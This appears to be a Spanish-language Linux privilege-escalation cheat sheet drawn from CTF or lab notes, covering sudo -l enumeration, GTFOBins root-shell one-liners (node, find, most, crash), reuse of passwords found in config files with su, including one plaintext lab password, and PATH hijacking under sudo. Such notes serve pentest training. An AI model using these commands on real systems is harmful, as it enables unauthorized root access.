# Sudo y su — binarios permitidos y credenciales reutilizadas

`sudo -l`, GTFOBins, contraseñas reutilizadas con `su` e hijack del PATH.

## 1. Punto de partida: enumeración

```
sudo -l
```

`sudo -l` es lo primero: lista qué binarios puedes ejecutar sin contraseña.

## 2. GTFOBins (abuso de binarios con sudo/SUID)

Buscar el binario en [https://gtfobins.github.io](https://gtfobins.github.io) y copiar el comando. Ejemplos usados en el repo:

**node:**

```
sudo node -e 'require("child_process").spawn("/bin/sh", {stdio: [0, 1, 2]})'
```

**crash (SUID):**

```
sudo /usr/bin/crash -h
```

**most (lectura de archivos como root):**

```
sudo -u root /usr/bin/most /root/root.txt
```

Dentro de `most` se lanza un shell con `!` y se sale con `q`.

**find (sudo):**

```
sudo /usr/bin/find . -exec /bin/sh -p \;
```

- Ejemplo real (**Promoción de Operaciones**): `sudo -l` → `(root) NOPASSWD: /usr/bin/find` → shell root → `cat /root/flag.txt`.
- `id` tras entrar muestra `uid=1001 ... euid=0(root)` — el privilegio es el **efectivo**.

## 5. Credenciales reutilizadas (`su`)

Las contraseñas encontradas en ficheros de configuración o vaults suelen reutilizarse en otras cuentas del mismo sistema:

```
su <usuario>
# contraseña encontrada en la configuración
cat user.txt
```

Ejemplos del repo:

- **Domino**: la contraseña de `config.php` (`D3v0ps!2024`) servía también para el usuario `devops`.
- **Monitor silencioso**: password de `secret.config` → SSH como `sysadmin`; password del vault KeePass → `su root`.

> Ojo: el usuario de un servicio web (`www-data`) normalmente **no** puede usar `su`; en ese caso reconéctate por SSH con esas credenciales.

## 6. Hijack del PATH

Si un script de `sudo` ejecuta un binario sin ruta absoluta (`find`, `ls`...), creamos uno falso en un directorio que controlamos:

```
echo "/bin/bash" > find
chmod 777 find
echo $PATH
```

Y ejecutamos el script forzando el PATH:

```
sudo PATH=/ruta/controlada:$PATH /ruta/controlada/script.sh
```
